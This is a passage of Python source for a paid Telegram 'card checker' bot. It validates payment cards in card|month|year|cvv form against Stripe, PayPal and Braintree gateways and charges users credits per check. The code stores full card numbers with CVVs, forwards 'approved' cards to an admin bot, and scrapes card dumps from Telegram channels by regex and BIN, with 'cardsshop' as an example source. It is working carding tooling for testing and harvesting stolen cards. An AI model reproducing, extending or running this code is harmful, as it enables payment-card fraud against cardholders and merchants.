            gateway_text = "🔍 **Select Gateway:**\n\n🟣 **Stripe Auth**\n💵 **Stripe Charge 1$**\n💳 **Stripe New 1$**\n💰 **Stripe Charge 9$**\n🔒 **Stripe CCN**\n💙 **PayPal 1$**\n💚 **PayPal 5$**\n🔐 **OTP**\n\n━━━━━━━━━━━━━━━━━━━━━━━━━"

        reply_markup = InlineKeyboardMarkup(keyboard)

        await update.message.reply_text(
            gateway_text,
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
    else:
        # In groups, ignore non-card messages to avoid spam
        # Only show error in private chats
        if not is_group:
            await update.message.reply_text(
                "❌ Invalid format!\n\n"
                "Please send card in format:\n"
                "`card|month|year|cvv`\n\n"
                "Example:\n"
                "`4263701612822988|02|26|990`\n\n"
                "Or use /start for all commands",
                parse_mode='Markdown'
            )


async def process_card_with_gateway(update, card_input: str, gateway_code: str = 'braintree', from_bulk=False):
    """
    Process card using specified gateway
    Works with both regular updates and callback queries
    """
    try:
        message = getattr(update, 'message', None)
        if message is None and hasattr(update, 'callback_query'):
            message = update.callback_query.message

        if message is None:
            print("❌ No message context available")
            return

        parts = card_input.split('|')
        if len(parts) != 4:
            try:
                await message.reply_text(
                    "❌ Invalid format! Use: `card|month|year|cvv`",
                    parse_mode='Markdown'
                )
            except:
                pass
            return

        cc_number = parts[0].strip()
        exp_month = parts[1].strip()
        exp_year = parts[2].strip()
        cvv = parts[3].strip()

        user_id = update.effective_user.id

        # Check cooldown (60 seconds between checks) - Admin bypass
        if user_id != ADMIN_ID:
            can_check, remaining_seconds = await asyncio.to_thread(check_cooldown, user_id, 60)
            if not can_check:
                try:
                    await message.reply_text(
                        f"⏳ <b>Please wait!</b>\n\n"
                        f"⚠️ You need to wait <code>{remaining_seconds}</code> seconds before your next check.\n\n"
                        f"⏰ Cooldown: <code>60 seconds</code> between checks\n"
                        f"🔄 Try again in: <code>{remaining_seconds}s</code>",
                        parse_mode='HTML'
                    )
                except:
                    pass
                return

        # Check if user has enough credits (Admin bypass)
        if user_id != ADMIN_ID:
            has_credits_result = await asyncio.to_thread(has_enough_credits, user_id)
            if not has_credits_result:
                user_credits = await asyncio.to_thread(get_user_credits, user_id)
                try:
                    await message.reply_text(
                        f"❌ <b>Insufficient Credits!</b>\n\n"
                        f"💳 Current Credits: <code>{user_credits}</code>\n"
                        f"🔸 Required: <code>1 credit per check</code>\n\n"
                        f"💰 <b>Purchase Credits:</b>\n"
                        f"Contact Admin: @fathiazzam_proo",
                        parse_mode='HTML'
                    )
                except:
                    pass
                return

        duplicate = await asyncio.to_thread(check_duplicate, cc_number, 7)
        if duplicate:
            try:
                await message.reply_text(
                    f"⚠️ **Card checked recently!**\n\n"
                    f"Card: `****{cc_number[-4:]}`\n"
                    f"Previous result: `{duplicate['status']}`\n"
                    f"Checked: `{duplicate['checked_at']}`\n\n"
                    f"Checking again...",
                    parse_mode='Markdown'
                )
            except:
                pass

        gateway = registry.get(gateway_code)
        if not gateway:
            try:
                await message.reply_text(
                    f"❌ Invalid gateway: {gateway_code}",
                    parse_mode='Markdown'
                )
            except:
                pass
            return

        # Use the existing message from callback query if available, otherwise create new one
        if hasattr(update, 'callback_query') and update.callback_query:
            processing_msg = update.callback_query.message
            try:
                await processing_msg.edit_text(
                    f"⏳ **Processing card...**\n\n"
                    f"Gateway: `{gateway.name}`\n"
                    f"Card: `****{cc_number[-4:]}`\n"
                    f"Expiry: `{exp_month}/{exp_year}`\n\n"
                    f"Please wait, this may take 20-60 seconds...",
                    parse_mode='Markdown'
                )
            except:
                pass
        else:
            processing_msg = await message.reply_text(
                f"⏳ **Processing card...**\n\n"
                f"Gateway: `{gateway.name}`\n"
                f"Card: `****{cc_number[-4:]}`\n"
                f"Expiry: `{exp_month}/{exp_year}`\n\n"
                f"Please wait, this may take 20-60 seconds...",
                parse_mode='Markdown'
            )

        import time
        start_time = time.time()

        # Track active check
        await increment_active_checks(user_id)

        try:
            result = await gateway.check_card(cc_number, exp_month, exp_year, cvv, user_id, False)
        finally:
            # Always decrement even if check fails
            await decrement_active_checks(user_id)

        elapsed_time = time.time() - start_time

        # Save result to database for ALL gateways and ALL users (Admin + Regular Users)
        await save_gateway_result(result, cc_number, exp_month, exp_year, cvv, user_id)

        status_emoji = "✅" if result['status'] == "Approved" or result['status'] == "Live" else "❌"

        # Deduct 1 credit after successful check (Admin bypass)
        if user_id != ADMIN_ID:
            remaining_credits = await asyncio.to_thread(deduct_credits, user_id, 1)
            print(f"💳 Credits deducted. Remaining: {remaining_credits}")

        bin_info = result.get('bin_info', {})
        country = bin_info.get('country', 'Unknown')
        country_code = bin_info.get('country_code', '')
        brand = bin_info.get('brand', 'Unknown')
        card_type = bin_info.get('type', 'Unknown')
        category = bin_info.get('category', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')

        country_flags = {
            'US': '🇺🇸', 'UK': '🇬🇧', 'CA': '🇨🇦', 'AU': '🇦🇺', 'DE': '🇩🇪', 'FR': '🇫🇷',
            'IT': '🇮🇹', 'ES': '🇪🇸', 'BR': '🇧🇷', 'MX': '🇲🇽', 'IN': '🇮🇳', 'CN': '🇨🇳',
            'JP': '🇯🇵', 'KR': '🇰🇷', 'RU': '🇷🇺', 'SA': '🇸🇦', 'AE': '🇦🇪', 'EG': '🇪🇬',
            'ZA': '🇿🇦', 'NG': '🇳🇬', 'AR': '🇦🇷', 'CL': '🇨🇱', 'CO': '🇨🇴', 'PE': '🇵🇪',
            'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'SE': '🇸🇪', 'NO': '🇳🇴',
            'DK': '🇩🇰', 'FI': '🇫🇮', 'PL': '🇵🇱', 'TR': '🇹🇷', 'GR': '🇬🇷', 'PT': '🇵🇹',
            'IE': '🇮🇪', 'NZ': '🇳🇿', 'SG': '🇸🇬', 'MY': '🇲🇾', 'TH': '🇹🇭', 'VN': '🇻🇳',
            'PH': '🇵🇭', 'ID': '🇮🇩', 'PK': '🇵🇰', 'BD': '🇧🇩', 'IL': '🇮🇱', 'QA': '🇶🇦',
            'KW': '🇰🇼', 'OM': '🇴🇲', 'BH': '🇧🇭', 'JO': '🇯🇴', 'LB': '🇱🇧', 'MA': '🇲🇦',
            'TN': '🇹🇳', 'DZ': '🇩🇿', 'KE': '🇰🇪', 'GH': '🇬🇭', 'UG': '🇺🇬', 'TZ': '🇹🇿'
        }

        country_flag = country_flags.get(country_code, '🌍')

        card_full = f"{cc_number}|{exp_month}|{exp_year}|{cvv}"

        bin_available = bank != 'Unknown' or brand != 'Unknown' or country != 'Unknown'

        # Send raw status/response to formatting function - it will handle ALL logic
        display_status = result['status']
        display_response = result.get('response', result.get('message', 'Unknown'))

        # Check for screenshot
        screenshot_path = result.get('screenshot')

        # Filter CCN results for Braintree - don't display to user
        result_type = result.get('result', result['status'])
        status_lower = result['status'].lower() if isinstance(result['status'], str) else ''
        result_type_lower = result_type.lower() if isinstance(result_type, str) else ''
        message_lower = display_response.lower() if isinstance(display_response, str) else ''

        # Check if this is a CCN result from Braintree
        is_ccn = (
                'ccn' in status_lower or
                'ccn' in result_type_lower or
                'cvv mismatch' in message_lower or
                'security code' in message_lower
        )

        if gateway_code == 'braintree' and is_ccn:
            print(f"🚫 CCN result in Braintree - skipping display, card saved to database")
            print(f"Status: {result['status']}, Result: {result_type}")
            await processing_msg.delete()
            # Card already saved to database, just don't show message to user
            return result['status']

        # Use new formatting function
        formatted_msg = format_card_result(
            card=card_full,
            gateway_name=gateway.name,
            status=display_status,
            response=display_response,
            brand=brand,
            card_type=card_type,
            bank=bank,
            country=country,
            country_code=country_code,
            username='fathiazzam',
            elapsed_time=elapsed_time,
            user_id=user_id,
            screenshot_path=screenshot_path
        )

        # If screenshot exists, send it with the message
        if screenshot_path and os.path.exists(screenshot_path):
            try:
                await processing_msg.delete()

                from telegram import InputFile
                with open(screenshot_path, 'rb') as photo:
                    await update.message.reply_photo(
                        photo=photo,
                        caption=formatted_msg,
                        parse_mode='HTML'
                    )

                os.remove(screenshot_path)
                print(f"✅ Screenshot sent and deleted: {screenshot_path}")
            except Exception as e:
                print(f"❌ Error sending screenshot: {e}")
                await processing_msg.edit_text(formatted_msg, parse_mode='HTML')
        else:
            await processing_msg.edit_text(formatted_msg, parse_mode='HTML')

        # Update last check time AFTER result is displayed (for cooldown tracking)
        # Admin bypass - no cooldown for admin
        if user_id != ADMIN_ID:
            await asyncio.to_thread(update_last_check_time, user_id)
            print(f"⏰ Last check time updated for user {user_id} - 60s cooldown starts now")

        # Send copy to Admin on Approved Bot - ONLY for Success/Approved/Charge results
        status_lower = result['status'].lower()
        is_success = any(keyword in status_lower for keyword in ['success', 'approved', 'live', 'charge'])

        if is_success:
            try:
                card_info = {
                    'card': card_full,
                    'full_result': {
                        'status': result['status'],
                        'message': result.get('response', result.get('message', 'Unknown')),
                        'gateway': gateway.name,
                        'bin_info': bin_info
                    }
                }
                await send_to_approved_bot(card_info, user_id)
                print(f"📤 Approved/Charged result sent to admin bot")
            except Exception as e:
                print(f"⚠️ Failed to send to approved bot: {e}")

        return result['status']

    except Exception as e:
        try:
            if hasattr(update, 'message') and update.message:
                await update.message.reply_text(
                    f"❌ **Error:**\n`{str(e)}`",
                    parse_mode='Markdown'
                )
            elif hasattr(update, 'callback_query') and update.callback_query:
                await update.callback_query.message.reply_text(
                    f"❌ **Error:**\n`{str(e)}`",
                    parse_mode='Markdown'
                )
        except:
            print(f"❌ Error in process_card_with_gateway: {e}")
        return None


async def process_card(update: Update, card_input: str, from_bulk=False):
    try:
        parts = card_input.split('|')
        if len(parts) != 4:
            await update.message.reply_text(
                "❌ Invalid format! Use: `card|month|year|cvv`",
                parse_mode='Markdown'
            )
            return

        cc_number = parts[0].strip()
        exp_month = parts[1].strip()
        exp_year = parts[2].strip()
        cvv = parts[3].strip()

        user_id = update.effective_user.id

        can_check, status, checks_today, daily_limit = await asyncio.to_thread(can_user_check, user_id)

        if not can_check:
            if status == "limit_reached":
                sub = await asyncio.to_thread(get_user_subscription, user_id)
                plan_name = "🆓 Free" if sub['plan'] == 'free' else "👑 Premium"
                await update.message.reply_text(
                    f"⚠️ **Daily Limit Reached!**\n\n"
                    f"Plan: {plan_name}\n"
                    f"Limit: `{daily_limit}` checks/day\n"
                    f"Used: `{checks_today}/{daily_limit}`\n\n"
                    f"Upgrade to Premium for unlimited checks!\n"
                    f"Contact admin for upgrade.",
                    parse_mode='Markdown'
                )
            else:
                await update.message.reply_text(
                    f"❌ **Error:** {status}",
                    parse_mode='Markdown'
                )
            return

        duplicate = await asyncio.to_thread(check_duplicate, cc_number, 7)
        if duplicate:
            await update.message.reply_text(
                f"⚠️ **Card checked recently!**\n\n"
                f"Card: `****{cc_number[-4:]}`\n"
                f"Previous result: `{duplicate['status']}`\n"
                f"Checked: `{duplicate['checked_at']}`\n\n"
                f"Checking again...",
                parse_mode='Markdown'
            )

        processing_msg = await update.message.reply_text(
            f"⏳ **Processing card...**\n\n"
            f"Card: `****{cc_number[-4:]}`\n"
            f"Expiry: `{exp_month}/{exp_year}`\n\n"
            f"Please wait, this may take 30-60 seconds...",
            parse_mode='Markdown'
        )

        result = await asyncio.to_thread(visit_website, cc_number, exp_month, exp_year, cvv, user_id)

        status_emoji = "✅" if result == "Approved" else "💳" if result == "LIVE" else "❌"

        remaining = ""

        await processing_msg.edit_text(
            f"{status_emoji} **Card check completed!**\n\n"
            f"Card: `****{cc_number[-4:]}`\n"
            f"Expiry: `{exp_month}/{exp_year}`\n"
            f"Status: `{result}`{remaining}\n\n"
            f"Results have been sent to your result channels.",
            parse_mode='Markdown'
        )

        return result

    except Exception as e:
        await update.message.reply_text(
            f"❌ **Error:**\n`{str(e)}`",
            parse_mode='Markdown'
        )
        return None


@admin_only
async def adduser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/adduser <user_id>`\n\n"
            "Example: `/adduser 123456789`",
            parse_mode='Markdown'
        )
        return

    try:
        new_user_id = int(context.args[0])
        admin_id = update.effective_user.id

        success = await asyncio.to_thread(
            add_authorized_user,
            new_user_id,
            f"user_{new_user_id}",
            "Unknown",
            admin_id,
            False
        )

        if success:
            await update.message.reply_text(
                f"✅ **User Added!**\n\n"
                f"User ID: `{new_user_id}`\n"
                f"Added by: `{admin_id}`\n\n"
                f"The user can now use the bot.",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ Failed to add user. Please try again.",
                parse_mode='Markdown'
            )

    except ValueError:
        await update.message.reply_text(
            "❌ Invalid user ID. Must be a number.",
            parse_mode='Markdown'
        )


@admin_only
async def removeuser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/removeuser <user_id>`\n\n"
            "Example: `/removeuser 123456789`",
            parse_mode='Markdown'
        )
        return

    try:
        user_id = int(context.args[0])
        admin_id = update.effective_user.id

        if user_id == admin_id:
            await update.message.reply_text(
                "❌ You cannot remove yourself!",
                parse_mode='Markdown'
            )
            return

        success = await asyncio.to_thread(remove_authorized_user, user_id)

        if success:
            await update.message.reply_text(
                f"✅ **User Removed!**\n\n"
                f"User ID: `{user_id}`\n\n"
                f"The user can no longer use the bot.",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ User not found or already removed.",
                parse_mode='Markdown'
            )

    except ValueError:
        await update.message.reply_text(
            "❌ Invalid user ID. Must be a number.",
            parse_mode='Markdown'
        )


@admin_only
async def users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    users = await asyncio.to_thread(get_authorized_users)

    if users:
        msg = "👥 **Authorized Users:**\n\n"
        for idx, user in enumerate(users, 1):
            admin_badge = "👑" if user['is_admin'] else ""
            username = user['username'] if user['username'] else 'Unknown'
            username_escaped = username.replace('_', '\\_').replace('*', '\\*').replace('[', '\\[').replace('`', '\\`')
            msg += f"{idx}. {admin_badge} `{user['user_id']}` - {username_escaped}\n   Added: {user['added_at']}\n\n"
        msg += f"**Total:** `{len(users)}` users"
    else:
        msg = "❌ No authorized users found."

    await update.message.reply_text(msg, parse_mode='Markdown')


@admin_only
async def makeadmin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/makeadmin <user_id>`\n\n"
            "Example: `/makeadmin 123456789`",
            parse_mode='Markdown'
        )
        return

    try:
        new_admin_id = int(context.args[0])
        current_admin_id = update.effective_user.id

        success = await asyncio.to_thread(
            add_authorized_user,
            new_admin_id,
            f"admin_{new_admin_id}",
            "Admin",
            current_admin_id,
            True
        )

        if success:
            await update.message.reply_text(
                f"✅ **Admin Granted!**\n\n"
                f"User ID: `{new_admin_id}`\n\n"
                f"This user now has administrator privileges.",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ Failed to grant admin rights.",
                parse_mode='Markdown'
            )

    except ValueError:
        await update.message.reply_text(
            "❌ Invalid user ID. Must be a number.",
            parse_mode='Markdown'
        )


async def myid_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "N/A"
    first_name = update.effective_user.first_name or "N/A"

    is_auth = await asyncio.to_thread(is_user_authorized, user_id)
    is_adm = await asyncio.to_thread(is_admin, user_id)

    status = "👑 Admin" if is_adm else "✅ Authorized" if is_auth else "🚫 Not Authorized"

    msg = f"""
📝 **Your Info:**

**ID:** `{user_id}`
**Username:** @{username}
**Name:** {first_name}
**Status:** {status}
"""

    await update.message.reply_text(msg, parse_mode='Markdown')


@authorized_only
async def myplan_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    sub = await asyncio.to_thread(get_user_subscription, user_id)
    credits = await asyncio.to_thread(get_user_credits, user_id)

    if not sub:
        await update.message.reply_text(
            "❌ No subscription found. Contact admin.",
            parse_mode='Markdown'
        )
        return

    plan_emoji = "👑" if sub['plan'] == 'premium' else "🆓"
    plan_name = "Premium" if sub['plan'] == 'premium' else "Free"

    msg = f"""
{plan_emoji} **Your Subscription**

**Plan:** {plan_name}
💳 **Credits:** `{credits}`
🔸 **Cost per check:** `1 credit`
"""

    if credits == 0:
        msg += f"\n💰 <b>Purchase Credits:</b>\nContact Admin: @fathiazzam_proo"

    await update.message.reply_text(msg, parse_mode='Markdown')


@admin_only
async def premium_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/premium <user_id>`\n\n"
            "Example: `/premium 123456789`",
            parse_mode='Markdown'
        )
        return

    try:
        target_user_id = int(context.args[0])
        admin_id = update.effective_user.id

        success = await asyncio.to_thread(upgrade_user_to_premium, target_user_id, admin_id)

        if success:
            await update.message.reply_text(
                f"✅ **Upgraded to Premium!**\n\n"
                f"User ID: `{target_user_id}`\n"
                f"Plan: 👑 Premium\n"
                f"Benefits: ✨ Unlimited checks",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ User not found or not authorized.\n\n"
                "Make sure the user is added first using /adduser",
                parse_mode='Markdown'
            )
    except ValueError:
        await update.message.reply_text(
            "❌ Invalid user ID. Must be a number.",
            parse_mode='Markdown'
        )


@admin_only
async def free_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: `/free <user_id>`\n\n"
            "Example: `/free 123456789`",
            parse_mode='Markdown'
        )
        return

    try:
        target_user_id = int(context.args[0])

        success = await asyncio.to_thread(downgrade_user_to_free, target_user_id)

        if success:
            await update.message.reply_text(
                f"✅ **Downgraded to Free!**\n\n"
                f"User ID: `{target_user_id}`\n"
                f"Plan: 🆓 Free\n"
                f"Limit: `10` checks/day",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ User not found.",
                parse_mode='Markdown'
            )
    except ValueError:
        await update.message.reply_text(
            "❌ Invalid user ID. Must be a number.",
            parse_mode='Markdown'
        )


@admin_only
async def subs_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    subs = await asyncio.to_thread(get_all_subscriptions)

    if subs:
        msg = "📊 **All Subscriptions:**\n\n"
        for idx, sub in enumerate(subs, 1):
            plan_emoji = "👑" if sub['plan'] == 'premium' else "🆓"
            username = sub['username'] if sub['username'] else 'Unknown'

            msg += f"{idx}. {plan_emoji} `{sub['user_id']}` - {username}\n   Plan: {sub['plan'].capitalize()}\n\n"

        msg += f"**Total Users:** `{len(subs)}`"
    else:
        msg = "❌ No subscriptions found."

    await update.message.reply_text(msg, parse_mode='Markdown')


@admin_only
async def addcredits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Add credits to user's balance (Admin only)"""
    if len(context.args) < 2:
        await update.message.reply_text(
            "❌ **Invalid format!**\n\n"
            "Usage: `/addcredits user_id amount`\n"
            "Example: `/addcredits 123456789 100`",
            parse_mode='Markdown'
        )
        return

    try:
        target_user_id = int(context.args[0])
        amount = int(context.args[1])

        if amount <= 0:
            await update.message.reply_text(
                "❌ Amount must be greater than 0.",
                parse_mode='Markdown'
            )
            return

        new_balance = await asyncio.to_thread(add_credits, target_user_id, amount)

        if new_balance is not None:
            await update.message.reply_text(
                f"✅ **Credits Added!**\n\n"
                f"User ID: `{target_user_id}`\n"
                f"💰 Amount: `+{amount}` credits\n"
                f"💳 New Balance: `{new_balance}` credits",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "❌ User not found or error adding credits.",
                parse_mode='Markdown'
            )
    except ValueError:
        await update.message.reply_text(
            "❌ Invalid input. User ID and amount must be numbers.",
            parse_mode='Markdown'
        )


@admin_only
async def stopbot_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop bot for all users (maintenance mode)"""
    global MAINTENANCE_MODE

    if MAINTENANCE_MODE:
        await update.message.reply_text(
            "⚠️ <b>Already in Maintenance Mode</b>\n\n"
            "The bot is already stopped for all users.",
            parse_mode='HTML'
        )
        return

    MAINTENANCE_MODE = True
    await update.message.reply_text(
        "🔧 <b>Maintenance Mode Activated</b>\n\n"
        "✅ Bot stopped for all users\n"
        "👑 Admin access: Active\n\n"
        "Use /startbot to resume normal operation.",
        parse_mode='HTML'
    )
    print("🔧 Maintenance mode activated by admin")


@admin_only
async def startbot_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Start bot for all users (exit maintenance mode)"""
    global MAINTENANCE_MODE

    if not MAINTENANCE_MODE:
        await update.message.reply_text(
            "⚠️ <b>Bot Already Running</b>\n\n"
            "The bot is not in maintenance mode.",
            parse_mode='HTML'
        )
        return

    MAINTENANCE_MODE = False
    await update.message.reply_text(
        "✅ <b>Bot Resumed</b>\n\n"
        "Bot is now available for all users.\n"
        "Normal operation restored.",
        parse_mode='HTML'
    )
    print("✅ Maintenance mode deactivated by admin")


@admin_only
async def createcode_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Create redeem codes (Admin only)"""
    if len(context.args) < 2:
        await update.message.reply_text(
            "❌ <b>Invalid format!</b>\n\n"
            "Usage: <code>/createcode count credits</code>\n"
            "Example: <code>/createcode 5 100</code>\n\n"
            "This will create 5 codes, each worth 100 credits.",
            parse_mode='HTML'
        )
        return

    try:
        count = int(context.args[0])
        credits = int(context.args[1])

        if count <= 0 or count > 50:
            await update.message.reply_text(
                "❌ Count must be between 1 and 50.",
                parse_mode='HTML'
            )
            return

        if credits <= 0:
            await update.message.reply_text(
                "❌ Credits must be greater than 0.",
                parse_mode='HTML'
            )
            return

        # Generate codes
        import random
        import string

        created_codes = []
        failed_codes = []

        for i in range(count):
            # Generate random 6-char code: FA-ABC123
            random_part = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
            code = f"FA-{random_part}"

            success = await asyncio.to_thread(create_redeem_code, code, credits, update.effective_user.id)

            if success:
                created_codes.append(code)
            else:
                failed_codes.append(code)

        # Send response
        msg = f"✅ <b>Codes Created!</b>\n\n"
        msg += f"📦 Generated: <code>{len(created_codes)}</code> codes\n"
        msg += f"💰 Credits per code: <code>{credits}</code>\n\n"
        msg += "<b>Codes:</b>\n"

        for code in created_codes:
            msg += f"<code>{code}</code>\n"

        if failed_codes:
            msg += f"\n⚠️ Failed: {len(failed_codes)} codes (duplicate)"

        await update.message.reply_text(msg, parse_mode='HTML')
        print(f"✅ Admin {update.effective_user.id} created {len(created_codes)} codes")

    except ValueError:
        await update.message.reply_text(
            "❌ Invalid input. Count and credits must be numbers.",
            parse_mode='HTML'
        )


@authorized_only
async def scrape_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Scrape cards from Telegram channel/group using Hunter Scraper"""
    user_id = update.effective_user.id

    if len(context.args) < 2:
        help_text = """🔍 <b>Hunter Scraper</b>

<b>Usage:</b>
<code>/scrape [days] [channel] [bin]</code>

<b>Parameters:</b>
• <code>days</code> - Number of days to scrape (e.g., 7, 30)
• <code>channel</code> - Channel/Group username (without @)
• <code>bin</code> - (Optional) Target specific BIN (e.g., 426370)

<b>Examples:</b>
<code>/scrape 7 ccchecker</code>
<code>/scrape 30 cardsshop 426370</code>

<b>Note:</b> You must be a member of the channel/group to scrape from it."""
        await update.message.reply_text(help_text, parse_mode='HTML')
        return

    try:
        days = int(context.args[0])
        channel = context.args[1].replace('@', '')
        target_bin = context.args[2] if len(context.args) > 2 else None

        if days <= 0 or days > 365:
            await update.message.reply_text(
                "❌ Days must be between 1 and 365",
                parse_mode='HTML'
            )
            return

        # Send processing message
        processing_msg = await update.message.reply_text(
            f"🔍 <b>Starting Hunter Scraper...</b>\n\n"
            f"📅 Days: <code>{days}</code>\n"
            f"📢 Channel: <code>@{channel}</code>\n" +
            (f"🎯 Target BIN: <code>{target_bin}</code>\n" if target_bin else "") +
            f"\n⏳ Please wait...",
            parse_mode='HTML'
        )

        # Get Telegram API credentials from environment
        api_id = int(os.getenv('TELEGRAM_API_ID', '0'))
        api_hash = os.getenv('TELEGRAM_API_HASH', '')
        session_string = os.getenv('TELEGRAM_SESSION', '')

        if not api_id or not api_hash or not session_string:
            await processing_msg.edit_text(
                "❌ <b>Configuration Error</b>\n\n"
                "Telegram API credentials not configured.\n"
                "Please contact the administrator.",
                parse_mode='HTML'
            )
            return

        # Scrape cards
        cards = []
        duplicates = set()

        # Calculate date range
        today = datetime.now()
        earlier = today - timedelta(days=days)
        date_limit = earlier.strftime('%Y-%m-%d')

        # Pattern for card extraction
        card_pattern = r'(\d{15,16})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})'

        async with TelegramClient(StringSession(session_string), api_id, api_hash) as client:
            try:
                entity = await client.get_entity(channel)

                async for message in client.iter_messages(entity):
                    if message.date.strftime('%Y-%m-%d') < date_limit:
                        break

                    if not message.text:
                        continue

                    # Find all card matches in message
                    matches = re.findall(card_pattern, str(message.text))

                    for match in matches:
                        card_num, mm, yy, cvv = match

                        # Convert 2-digit year to 4-digit
                        if len(yy) == 2:
                            yy = f"20{yy}"

                        card = f"{card_num}|{mm}|{yy}|{cvv}"

                        # Check if valid format
                        if len(card) not in [26, 28]:
                            continue

                        # Skip duplicates
                        if card in duplicates:
                            continue

                        duplicates.add(card)

                        # Filter by BIN if specified
                        if target_bin:
                            if not card_num.startswith(target_bin):
                                continue

                        cards.append(card)

                # Send results
                if cards:
                    # Create file content
                    file_content = '\n'.join(cards)
                    filename = f"{channel}_{days}days"
                    if target_bin:
                        filename += f"_{target_bin}"
                    filename += ".txt"

                    # Send file
                    await update.message.reply_document(
                        document=file_content.encode('utf-8'),
                        filename=filename,
                        caption=f"✅ <b>Scraping Complete!</b>\n\n"
                                f"📊 Total Cards: <code>{len(cards)}</code>\n"
                                f"📅 Period: Last <code>{days}</code> days\n"
                                f"📢 Channel: <code>@{channel}</code>" +
                                (f"\n🎯 BIN: <code>{target_bin}</code>" if target_bin else ""),
                        parse_mode='HTML'
                    )

                    await processing_msg.delete()
                    print(f"✅ User {user_id} scraped {len(cards)} cards from @{channel}")
                else:
                    await processing_msg.edit_text(
                        "❌ <b>No Cards Found</b>\n\n"
                        f"No cards found in @{channel} for the last {days} days." +
                        (f"\nBIN filter: {target_bin}" if target_bin else ""),
                        parse_mode='HTML'
                    )

            except Exception as e:
                error_msg = str(e)
                if 'No user has' in error_msg or 'not found' in error_msg.lower():
                    await processing_msg.edit_text(
                        f"❌ <b>Channel Not Found</b>\n\n"
                        f"Could not find channel/group: <code>@{channel}</code>\n\n"
                        f"Make sure:\n"
                        f"• The channel/group exists\n"
                        f"• You are a member\n"
                        f"• The username is correct",
                        parse_mode='HTML'
                    )
                else:
                    await processing_msg.edit_text(
                        f"❌ <b>Error</b>\n\n"
                        f"An error occurred while scraping:\n"
                        f"<code>{error_msg[:200]}</code>",
                        parse_mode='HTML'
                    )
                print(f"❌ Scraping error for user {user_id}: {error_msg}")

    except ValueError:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Days must be a number.\n\n"
            "Example: <code>/scrape 7 ccchecker</code>",
            parse_mode='HTML'
        )
    except Exception as e:
        await update.message.reply_text(
            f"❌ <b>Unexpected Error</b>\n\n"
            f"<code>{str(e)[:200]}</code>",
            parse_mode='HTML'
        )
        print(f"❌ Unexpected scraping error: {str(e)}")


@admin_only
async def autoscrape_debug_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Debug AutoScrape issues (Admin only)"""
    global AUTO_SCRAPE_MANAGER

    status_msg = "🔧 <b>AutoScrape Debug Info</b>\n\n"

    # Check if manager exists
    if not AUTO_SCRAPE_MANAGER:
        status_msg += "❌ <b>Status:</b> Manager not initialized\n"
    else:
        # Check running status
        if AUTO_SCRAPE_MANAGER.running:
            status_msg += "✅ <b>Status:</b> Running\n\n"

            # Show session count
            active_sessions = len(AUTO_SCRAPE_MANAGER.sessions)
            status_msg += f"📊 <b>Active Sessions:</b> {active_sessions}\n"
        else:
            status_msg += "❌ <b>Status:</b> Offline\n\n"

            # Show error details if available
            if hasattr(AUTO_SCRAPE_MANAGER, 'error_message') and AUTO_SCRAPE_MANAGER.error_message:
                status_msg += "<b>📋 Error Details:</b>\n"
                status_msg += f"<pre>{AUTO_SCRAPE_MANAGER.error_message}</pre>\n\n"

    # Show secrets status
    import os
    api_id = os.getenv('TELEGRAM_API_ID', '')
    api_hash = os.getenv('TELEGRAM_API_HASH', '')
    session = os.getenv('TELEGRAM_SESSION', '')

    status_msg += "<b>🔐 Secrets Status:</b>\n"
    status_msg += f"• TELEGRAM_API_ID: {'✅ Set' if api_id else '❌ Missing'}\n"
    status_msg += f"• TELEGRAM_API_HASH: {'✅ Set' if api_hash else '❌ Missing'}\n"
    status_msg += f"• TELEGRAM_SESSION: {'✅ Set (' + str(len(session)) + ' chars)' if session else '❌ Missing'}\n\n"

    status_msg += "<b>💡 Fix Instructions:</b>\n"
    status_msg += "1. Stop Production deployment if running\n"
    status_msg += "2. Run: <code>python generate_session.py</code>\n"
    status_msg += "3. Update TELEGRAM_SESSION secret\n"
    status_msg += "4. Restart bot\n"

    await update.message.reply_text(status_msg, parse_mode='HTML')


@admin_only
async def autoscrape_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Manage automatic card scraping from channels"""
    global AUTO_SCRAPE_MANAGER
    user_id = update.effective_user.id

    if not context.args:
        help_text = """🤖 <b>Auto-Scrape Manager</b>

<b>Usage:</b>
<code>/autoscrape start [channel] [bin]</code> - Start auto-scraping
<code>/autoscrape stop</code> - Stop all your sessions
<code>/autoscrape status</code> - View active sessions

<b>Parameters:</b>
• <code>channel</code> - Channel/Group username (without @)
• <code>bin</code> - (Optional) Target specific BIN (e.g., 426370)

<b>Examples:</b>
<code>/autoscrape start ccchecker</code>
<code>/autoscrape start cardsshop 426370</code>
<code>/autoscrape status</code>
